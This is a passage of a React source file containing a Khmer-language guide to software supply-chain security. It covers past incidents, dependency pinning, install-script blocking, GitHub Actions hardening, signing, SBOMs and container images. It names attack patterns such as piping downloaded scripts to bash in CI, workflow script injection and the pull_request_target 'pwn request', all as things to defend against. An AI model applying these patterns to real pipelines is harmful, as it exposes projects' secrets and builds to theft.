                  មាន backdoor ដែលទៅដល់អតិថិជនរាប់ពាន់។
                </td>
                <td>
                  ហត្ថលេខាត្រឹមត្រូវគ្រាន់តែបញ្ជាក់ថានរណាជាអ្នក build មិនមែនថា build
                  នោះស្អាតទេ។ ពង្រឹង និងញែកប្រព័ន្ធ build ដាច់ដោយឡែក។
                </td>
              </tr>
              <tr>
                <td>Codecov (2021)</td>
                <td>
                  ចាប់ពីថ្ងៃទី 31 ខែមករា ឆ្នាំ 2021 storage key ដែលលេចធ្លាយបានអនុញ្ញាតឱ្យ
                  អ្នកវាយប្រហារកែប្រែ script Bash Uploader ដែល CI pipelines រាប់ពាន់
                  បានទាញយក និងដំណើរការ។ វាបានផ្ញើ environment variables របស់ពួកគេ
                  រួមទាំង secrets ទៅអ្នកវាយប្រហារ។ វាត្រូវបានរកឃើញនៅថ្ងៃទី 1 ខែមេសា។
                </td>
                <td>
                  កុំ <code>curl | bash</code> scripts ដែលមិនបានផ្ទៀងផ្ទាត់នៅក្នុង CI។
                  សន្មតថាអ្វីៗនៅក្នុង environment របស់ CI អាចលេចធ្លាយ;
                  ធ្វើឱ្យ secrets មានអាយុខ្លី។
                </td>
              </tr>
              <tr>
                <td>xz-utils (2024, CVE-2024-3094)</td>
                <td>
                  បន្ទាប់ពីប្រហែលពីរឆ្នាំនៃការកសាងការទុកចិត្តជា co-maintainer
                  អ្នកវាយប្រហារម្នាក់បានលាក់ backdoor នៅក្នុង release tarballs
                  របស់ xz 5.6.0 និង 5.6.1 ដែលផ្តោតលើ SSH servers។ វិស្វករម្នាក់
                  បានកត់សម្គាល់ឃើញ SSH login យឺតជាងមុន ហើយចាប់បានវា មុនពេល
                  distributions ស្ថិរភាពភាគច្រើនបញ្ចេញវា។
                </td>
                <td>
                  Release tarballs អាចខុសពី source នៅក្នុង Git។ Reproducible builds
                  និងការផ្តល់មូលនិធិដល់ maintainers ដែលធ្វើការហួសកម្លាំង គឺជាការងារសុវត្ថិភាព។
                </td>
              </tr>
              <tr>
                <td>tj-actions/changed-files (2025, CVE-2025-30066)</td>
                <td>
                  នៅថ្ងៃទី 14 និង 15 ខែមីនា ឆ្នាំ 2025 version tags របស់ action នេះ (v1
                  ដល់ v45.0.7) ត្រូវបានផ្លាស់ទៅ commit ព្យាបាទមួយ ដែលបោះពុម្ព CI secrets
                  ទៅក្នុង build logs នៃគ្រប់ workflow ដែលប្រើវា ហើយ logs ទាំងនោះ
                  ជាសាធារណៈសម្រាប់ repositories សាធារណៈ។
                </td>
                <td>
                  Tags អាចផ្លាស់ទីបាន; commit SHAs មិនអាចទេ។ Pin actions ទៅ SHA ពេញលេញ។
                </td>
              </tr>
              <tr>
                <td>Worm Shai-Hulud លើ npm (2025)</td>
                <td>
                  Worm ដែលចម្លងខ្លួនឯងបានលួចចូល npm packages ជាង 500។ វាលួច
                  GitHub tokens និង cloud keys ពីម៉ាស៊ីនអ្នកអភិវឌ្ឍ និង CI
                  បន្ទាប់មកប្រើ npm credentials ដែលលួចបាន ដើម្បីបោះពុម្ពផ្សាយ
                  versions ដែលឆ្លងមេរោគនៃ packages ផ្ទាល់ខ្លួនរបស់ជនរងគ្រោះ។
                </td>
                <td>
                  Install scripts ដំណើរការជាមួយ credentials របស់អ្នក។ រារាំងវាជាលំនាំដើម
                  ពន្យារ versions ថ្មីស្រឡាង ហើយជំនួស publish tokens អាយុវែង
                  ដោយ trusted publishing។
                </td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>3. Dependencies</h2>
        <h3>Lockfiles និងការដំឡើងដែលអាចបង្កើតឡើងវិញបាន</h3>
        <p>
          Version range ដូចជា <code>^4.21.0</code> មានន័យថាការដំឡើងនៅថ្ងៃស្អែក
          អាចទាញយក version ដែលគ្មាននរណាពិនិត្យ។ Lockfile pin គ្រប់ package
          ទាំង direct និង transitive ទៅ version ច្បាស់លាស់ និង integrity hash។
          Commit វា ហើយដំឡើងពីវានៅក្នុង CI៖
        </p>
        <pre>
          <code>{LOCKFILE}</code>
        </pre>
        <p>
          គំនិតដូចគ្នាអនុវត្តនៅកន្លែងផ្សេងទៀត៖ <code>pnpm-lock.yaml</code> ជាមួយ{' '}
          <code>pnpm install --frozen-lockfile</code>,{' '}
          <code>yarn.lock</code> ជាមួយ <code>yarn install --immutable</code>,{' '}
          <code>pubspec.lock</code> សម្រាប់ Flutter apps និង Gradle dependency
          locking ឬ versions ច្បាស់លាស់របស់ Maven សម្រាប់ Java។
        </p>

        <h3>ទុកឱ្យ versions ថ្មីចាស់បន្តិចសិន មុនពេលអ្នកយកវា</h3>
        <p>
          Releases ព្យាបាទជាធម្មតាត្រូវបានរកឃើញ និងដកចេញក្នុងរយៈពេលពីរបីម៉ោង
          ឬពីរបីថ្ងៃ។ ការរង់ចាំពីរបីថ្ងៃមុនពេលប្រើ version ថ្មី ជៀសវាងភាគច្រើននៃពួកវា
          ដោយស្ទើរតែគ្មានការចំណាយ។ អ្នកអាចកំណត់វានៅក្នុង npm ផ្ទាល់ នៅក្នុង
          Dependabot ឬនៅក្នុង Renovate៖
        </p>
        <pre>
          <code>{MIN_AGE}</code>
        </pre>
        <pre>
          <code>{DEPENDABOT}</code>
        </pre>
        <pre>
          <code>{RENOVATE}</code>
        </pre>
        <p>
          Dependabot អនុវត្ត cooldown លំនាំដើម 3 ថ្ងៃលើ version updates រួចហើយ។
          Security updates រំលង cooldown ដូច្នេះអ្នកនៅតែទទួលបានការជួសជុលបន្ទាន់ភ្លាមៗ។
        </p>

        <h3>Install scripts</h3>
        <p>
          Scripts <code>preinstall</code>, <code>install</code> និង{' '}
          <code>postinstall</code> របស់ package មួយដំណើរការលើម៉ាស៊ីន ឬ CI runner
          របស់អ្នកក្នុងអំឡុង <code>npm install</code> ដោយមានសិទ្ធិចូលប្រើឯកសារ, tokens
          និងបណ្តាញរបស់អ្នក។ នោះហើយជារបៀបដែល Shai-Hulud បានរីករាលដាល។ ចាប់តាំងពី
          npm 12 មក install scripts របស់ dependencies ត្រូវបានរារាំងជាលំនាំដើម
          ហើយអ្នកអនុម័តតែមួយចំនួនតូចដែលត្រូវការវា (ជាធម្មតា native modules ដូចជា{' '}
          <code>sharp</code> ឬ <code>esbuild</code>); ការអនុម័តត្រូវបានរក្សាទុកក្នុង field{' '}
          <code>allowScripts</code> នៅក្នុង <code>package.json</code>៖
        </p>
        <pre>
          <code>{SCRIPTS}</code>
        </pre>
        <p>
          នៅលើ npm 11 និងមុននោះ <code>--ignore-scripts</code> (ឬ{' '}
          <code>npm config set ignore-scripts true</code>) គឺជាវិធីស្មើគ្នាដែលគ្រើម។
          វារារាំងគ្រប់ scripts ដូច្នេះ packages ដែលត្រូវការជំហាន build នឹងខូច
          រហូតដល់អ្នកដំណើរការ <code>npm rebuild &lt;pkg&gt;</code> សម្រាប់ពួកវា។
          ការធ្វើឱ្យ npm ទាន់សម័យគឺជាដំណោះស្រាយល្អជាង។
        </p>

        <h3>ការជ្រើសរើស និងការត្រួតពិនិត្យ packages</h3>
        <ul>
          <li>
            មុនពេលបន្ថែម dependency សូមពិនិត្យឈ្មោះពិតប្រាកដនៅលើ registry,
            ចំនួនទាញយក, link repository, ប្រវត្តិ releases និង maintainers របស់វា។
            Package ថ្មីស្រឡាងដែលមានឈ្មោះខុសតែមួយអក្សរពី package ពេញនិយម គឺជាសញ្ញាព្រមាន។
          </li>
          <li>
            ចូលចិត្ត dependencies តិចជាង។ Helper 10 បន្ទាត់ដែលអ្នកសរសេរខ្លួនឯង
            មិនអាចត្រូវគេដណ្តើមបានទេ។
          </li>
          <li>
            ដំណើរការ <code>npm audit</code> នៅក្នុង CI ហើយអាន{' '}
            <strong>Dependency review</strong> នៅក្នុង pull requests។ សម្រាប់ Java
            ប្រើ OWASP Dependency-Check ឬ Dependabot សម្រាប់ Maven និង Gradle។
          </li>
          <li>
            OpenSSF Scorecard វាយតម្លៃការអនុវត្តរបស់ project មួយ៖ branch protection,
            code review, pinned dependencies, signed releases ជាដើម។
          </li>
        </ul>
        <pre>
          <code>{SCORECARD}</code>
        </pre>

        <h2>4. ការពង្រឹង GitHub Actions</h2>
        <h3>Pin actions ទៅ commit SHAs</h3>
        <p>
          <code>uses: owner/action@v4</code> ដំណើរការអ្វីក៏ដោយដែល tag នោះចង្អុលទៅ
          នៅថ្ងៃនេះ។ អ្នកណាដែលគ្រប់គ្រង repository រួមទាំងអ្នកវាយប្រហារដែលលួច
          token របស់ maintainer អាចផ្លាស់ទី tag បាន។ Commit SHA ពេញលេញ 40 តួអក្សរ
          មិនអាចផ្លាស់ប្តូរបានទេ៖
        </p>
        <pre>
          <code>{PINNED}</code>
        </pre>
        <p>
          Dependabot (ecosystem <code>github-actions</code>) និង Renovate
          (<code>helpers:pinGitHubActionDigests</code>) ធ្វើឱ្យ SHAs ដែលបាន pin
          ទាន់សម័យជានិច្ច ដូច្នេះការ pin មិនមានន័យថាធ្លាក់ពីក្រោយទេ។
        </p>

        <h3>Tokens ដែលមានសិទ្ធិតិចបំផុត</h3>
        <p>
          គ្រប់ job ទទួលបាន <code>GITHUB_TOKEN</code>។ កំណត់លំនាំដើមរបស់ workflow
          ឱ្យអានបានតែប៉ុណ្ណោះ ហើយផ្តល់ scopes បន្ថែមតែដល់ job ដែលត្រូវការវា។
          ត្រូវកំណត់លំនាំដើមរបស់ repository ផងដែរ (Settings → Actions → General →
          Workflow permissions) ឱ្យអានបានតែប៉ុណ្ណោះ។
        </p>
        <pre>
          <code>{PERMISSIONS}</code>
        </pre>

        <h3>Script injection</h3>
        <p>
          Expressions <code>{'${{ }}'}</code> ត្រូវបានជំនួសដោយអត្ថបទ មុនពេល shell
          ដំណើរការ។ បើអត្ថបទនោះមកពីអ្នកវាយប្រហារ ដូចជាចំណងជើង issue, ចំណងជើង PR,
          ឈ្មោះ branch ឬ commit message វាក្លាយជាកូដ៖
        </p>
        <pre>
          <code>{INJECTION}</code>
        </pre>
        <p>
          ចាត់ទុកអ្វីៗទាំងអស់នៅក្រោម <code>github.event</code> ដែលអ្នកប្រើអាចវាយបាន
          បូកនឹង <code>github.head_ref</code> ថាមិនគួរទុកចិត្ត។
        </p>

        <h3>Triggers ដែលគ្រោះថ្នាក់</h3>
        <p>
          <code>pull_request</code> ពី fork ដំណើរការដោយគ្មាន secrets របស់អ្នក
          និងជាមួយ token អានបានតែប៉ុណ្ណោះ ដែលមានសុវត្ថិភាព។{' '}
          <code>pull_request_target</code> និង <code>workflow_run</code> ដំណើរការនៅក្នុង
          context នៃ repository របស់អ្នក ជាមួយ secrets។ ការផ្សំពួកវាជាមួយការ checkout
          កូដរបស់ PR គឺជា &ldquo;pwn request&rdquo; បុរាណ៖
        </p>
        <pre>
          <code>{PULL_REQUEST_TARGET}</code>
        </pre>

        <h3>OIDC ជំនួសឱ្យ cloud keys ដែលរក្សាទុក</h3>
        <p>
          Cloud access key ដែលរក្សាទុកជា GitHub secret ដំណើរការពីគ្រប់ទីកន្លែង
          ជារៀងរហូត រហូតដល់មាននរណាម្នាក់ប្តូរវា។ ជាមួយ OpenID Connect, job
          ស្នើសុំ token ដែលមានហត្ថលេខាពី GitHub, អ្នកផ្តល់ cloud ពិនិត្យថាវាមកពី
          repository, branch និង environment ណា ហើយប្រគល់ credentials
          ដែលផុតកំណត់ក្នុងរយៈពេលមួយម៉ោង។ AWS, Google Cloud, Azure, Vercel និង
          npm ទាំងអស់គាំទ្រវា។
        </p>
        <pre>
          <code>{OIDC}</code>
        </pre>
        <p>
          <strong>Environment</strong> ដែលត្រូវបានការពារ បន្ថែមអ្នកពិនិត្យដែលតម្រូវ,
          ពេលរង់ចាំ និងការកំណត់ branch មុនពេល deployment job អាចចាប់ផ្តើម
          ឬអាន secrets របស់ environment នោះ។
        </p>

        <h3>Lint workflows របស់អ្នក</h3>
        <p>
          <code>zizmor</code> ពិនិត្យឯកសារ workflow សម្រាប់អ្វីៗទាំងអស់នៅក្នុងផ្នែកនេះ
          ហើយអាចដំណើរការនៅក្នុង CI៖
        </p>
        <pre>
          <code>{ZIZMOR}</code>
        </pre>

        <h2>5. Artifacts: SBOMs, ហត្ថលេខា និង provenance</h2>
        <h3>ដឹងពីអ្វីដែលអ្នកបញ្ចេញ៖ SBOMs</h3>
        <p>
          Software Bill of Materials រាយបញ្ជីគ្រប់សមាសធាតុនៅក្នុង build មួយ។
          ពេលឧប្បត្តិហេតុបែប xz បន្ទាប់កើតឡើង SBOM ឆ្លើយសំណួរ &ldquo;តើយើង
          រងផលប៉ះពាល់ទេ?&rdquo; ក្នុងរយៈពេលប៉ុន្មាននាទី ជំនួសឱ្យប៉ុន្មានថ្ងៃ។ CycloneDX
          និង SPDX គឺជាទម្រង់ស្តង់ដារទាំងពីរ។
        </p>
        <pre>
          <code>{SBOM}</code>
        </pre>

        <h3>ចុះហត្ថលេខាលើអ្វីដែលអ្នកបោះពុម្ពផ្សាយ</h3>
        <p>
          <code>cosign</code> របស់ Sigstore ចុះហត្ថលេខាលើ container images និងឯកសារ
          ដោយគ្មាន keys អាយុវែង។ ហត្ថលេខាត្រូវបានភ្ជាប់ទៅនឹងអត្តសញ្ញាណមួយ
          ឧទាហរណ៍ &ldquo;workflow <code>release.yml</code> នៅក្នុង{' '}
          <code>my-org/my-app</code>&rdquo; ហើយត្រូវបានកត់ត្រានៅក្នុង transparency log
          សាធារណៈ។
        </p>
        <pre>
          <code>{COSIGN}</code>
        </pre>

        <h3>npm: trusted publishing និង provenance</h3>
        <p>
          npm token អាយុវែងនៅក្នុង CI គឺពិតជាអ្វីដែល Shai-Hulud បានប្រមូល។
          Trusted publishing ជំនួសវាដោយ OIDC៖ npm ទទួលយកការបោះពុម្ពផ្សាយតែពី
          workflow ដែលអ្នកបានដាក់ឈ្មោះ ហើយភ្ជាប់ provenance statement ដោយស្វ័យប្រវត្តិ
          ដែលភ្ជាប់ package ទៅនឹង source commit និង build របស់វា។ អ្នកប្រើអាចពិនិត្យវា
          ដោយ <code>npm audit signatures</code>។
        </p>
        <pre>
          <code>{NPM_PUBLISH}</code>
        </pre>
        <p>
          សម្រាប់ការគ្រប់គ្រងបន្ថែម អនុញ្ញាតឱ្យ trusted publisher ធ្វើតែ{' '}
          <code>npm stage publish</code> ប៉ុណ្ណោះ៖ CI upload release ហើយវាចេញជាសាធារណៈ
          តែបន្ទាប់ពី maintainer អនុម័តវាជាមួយ 2FA។ នៅពេល trusted publishing
          ដំណើរការហើយ កំណត់ package ឱ្យមិនអនុញ្ញាតការបោះពុម្ពផ្សាយដោយប្រើ token។
        </p>

        <h3>កម្រិត SLSA</h3>
        <p>
          SLSA (Supply-chain Levels for Software Artifacts) គឺជាបញ្ជីពិនិត្យសម្រាប់
          កម្រិតនៃភាពគួរទុកចិត្តរបស់ build មួយ។ Build track របស់ v1.1 មានបួនកម្រិត៖
        </p>
        <div className="doc__table">
          <table>
            <thead>
              <tr>
                <th>កម្រិត</th>
                <th>តម្រូវឱ្យមាន</th>
                <th>ការពារប្រឆាំងនឹង</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td>Build L0</td>
                <td>គ្មានអ្វីទេ</td>
                <td>គ្មានអ្វីទេ</td>
              </tr>
              <tr>
                <td>Build L1</td>
                <td>មាន provenance ដែលបង្ហាញពីរបៀបដែល package ត្រូវបាន build</td>
                <td>កំហុស; ធ្វើឱ្យ builds មានឯកសារ និងអាច debug បាន</td>
              </tr>
              <tr>
                <td>Build L2</td>
                <td>Provenance ដែលមានហត្ថលេខា បង្កើតដោយ hosted build platform</td>
                <td>ការកែប្រែក្រោយពេល build</td>
              </tr>
              <tr>
                <td>Build L3</td>
                <td>Build platform ដែលបានពង្រឹង ញែក runs ដាច់ពីគ្នា និងការពារ signing keys</td>
                <td>ការកែប្រែក្នុងអំឡុងពេល build រួមទាំងដោយ builds ផ្សេងទៀត</td>
              </tr>
            </tbody>
          </table>
        </div>
        <p>
          npm trusted publishing ពី GitHub-hosted runners ឬ GitHub artifact
          attestations នាំ projects ភាគច្រើនដល់ Build L2 ដោយ YAML ពីរបីបន្ទាត់។
        </p>

        <h2>6. Container base images</h2>
        <p>
          គ្រប់ package នៅក្នុង base image របស់អ្នក គឺជាអ្វីដែលត្រូវ patch និងជាអ្វីដែល
          អ្នកវាយប្រហារអាចប្រើបាន។ ប្រើ images តូចៗ build នៅក្នុង stage មួយ ហើយដំណើរការ
          នៅក្នុង stage មួយទៀត និង pin តាម digest ដើម្បីកុំឱ្យ tag ដែលត្រូវបាន push
          ម្តងទៀតអាចផ្លាស់ប្តូរអ្វីដែលអ្នក build ពីលើបាន៖
        </p>
        <pre>
          <code>{DOCKERFILE}</code>
        </pre>
        <p>
          Distroless images មានតែ runtime និង libraries របស់វាប៉ុណ្ណោះ៖ គ្មាន shell
          គ្មាន package manager។ ការ debug ពិបាកជាង ដូច្នេះប្រើ variants{' '}
          <code>:debug</code> នៅលើម៉ាស៊ីនផ្ទាល់។ ស្កេន images នៅក្នុង CI ហើយ build
          ឡើងវិញជាប្រចាំ ដើម្បីទទួលបានការជួសជុល base-image; Dependabot អាច
          update digests ដែលបាន pin នៅក្នុង Dockerfiles ផងដែរ។
        </p>
        <pre>
          <code>{TRIVY}</code>
        </pre>

        {learn.km.bottom}

        <h2>បញ្ជីពិនិត្យ</h2>
        <ul>
          <li>Lockfiles ត្រូវបាន commit ហើយ CI ដំឡើងដោយ <code>npm ci</code> ឬវិធីស្មើគ្នា។</li>
          <li>Versions ថ្មីរបស់ dependencies រង់ចាំពីរបីថ្ងៃ (<code>min-release-age</code>, Dependabot <code>cooldown</code> ឬ Renovate <code>minimumReleaseAge</code>)។</li>
          <li>Install scripts របស់ dependencies ត្រូវបានរារាំង លុះត្រាតែបានពិនិត្យ និងអនុម័ត។</li>
          <li>Dependencies ថ្មីត្រូវបានពិនិត្យរក typosquatting, ម្ចាស់ និងការថែទាំ មុនពេលបន្ថែម។</li>
          <li><code>npm audit</code> ឬ dependency scanner ដំណើរការនៅក្នុង CI។</li>
          <li>គ្រប់ action ភាគីទីបីត្រូវបាន pin ទៅ commit SHA ពេញលេញ ហើយរក្សាឱ្យទាន់សម័យដោយ Dependabot ឬ Renovate។</li>
          <li>Workflows មានលំនាំដើម <code>permissions: contents: read</code>; jobs ស្នើសុំតែអ្វីដែលវាប្រើ។</li>
          <li>គ្មានតម្លៃ <code>{'${{ github.event.* }}'}</code> ណាត្រូវបានបិទភ្ជាប់ដោយផ្ទាល់ចូលក្នុង script <code>run:</code> ទេ។</li>
          <li><code>pull_request_target</code> មិនដែល checkout ឬដំណើរការកូដរបស់ PR ទេ។</li>
          <li>ការចូលប្រើ cloud និង npm ពី CI ប្រើ OIDC មិនមែន keys អាយុវែងដែលរក្សាទុកទេ។</li>
          <li>ការ deploy ទៅ production ប្រើ environment ដែលត្រូវបានការពារ ជាមួយអ្នកពិនិត្យដែលតម្រូវ។</li>
          <li><code>zizmor</code> ដំណើរការលើការផ្លាស់ប្តូរ workflow។</li>
          <li>Releases មាន SBOM, ហត្ថលេខា ឬ provenance ហើយ packages ដែលបោះពុម្ពផ្សាយប្រើ trusted publishing។</li>
          <li>Container images មានទំហំតូច, pin តាម digest, មិនដំណើរការជា root ហើយត្រូវបានស្កេននៅក្នុង CI។</li>
        </ul>

        <div className="doc__refs">
          <h2>ឯកសារយោងផ្លូវការ</h2>
          <ul>
            {references.map((item) => (
              <li key={item.href}>
                <Ext href={item.href}>{item.km}</Ext>
              </li>
            ))}
          </ul>
        </div>
      </>
    ),
  },
}
